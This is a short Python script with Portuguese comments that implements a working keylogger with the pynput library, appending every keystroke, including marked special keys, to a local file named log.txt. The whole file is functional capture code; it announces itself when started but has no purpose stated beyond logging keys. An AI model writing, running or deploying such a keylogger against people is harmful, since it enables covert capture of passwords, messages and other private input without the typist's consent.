from pynput import keyboard

# Define o nome do arquivo de log
ARQUIVO_LOG = "log.txt"

# Teclas especiais que não queremos logar ou que trataremos de forma diferente
ignorar = {
    keyboard.Key.shift,
    keyboard.Key.shift_r,
    keyboard.Key.ctrl_l,
    keyboard.Key.ctrl_r,
    keyboard.Key.caps_lock,
    keyboard.Key.cmd,
    keyboard.Key.alt_l,
    keyboard.Key.alt_r
}

def on_press(key):
    # Abre o arquivo de log no modo 'append' (adicionar) com encoding utf-8
    with open(ARQUIVO_LOG, "a", encoding="utf-8") as f:
        try:
           
            f.write(key.char)
        except AttributeError:

            if key == keyboard.Key.space:
                f.write(" ")
            elif key == keyboard.Key.enter:
                f.write("\n")
            elif key == keyboard.Key.tab:
                f.write("\t")
            elif key == keyboard.Key.backspace:
                f.write("<BS>") # Escreve <BS> para Backspace
            elif key == keyboard.Key.esc:
                f.write("[ESC]")
            elif key in ignorar:
                pass 
            else:
                # Escreve o nome da tecla especial (ex: [Key.f1])
                f.write(f"[{key}]")

print(f"Iniciando keylogger. As teclas serão salvas em '{ARQUIVO_LOG}'.")
print("Feche esta janela ou pressione Ctrl+C para parar.")

with keyboard.Listener(on_press=on_press) as listener:
    listener.join()
           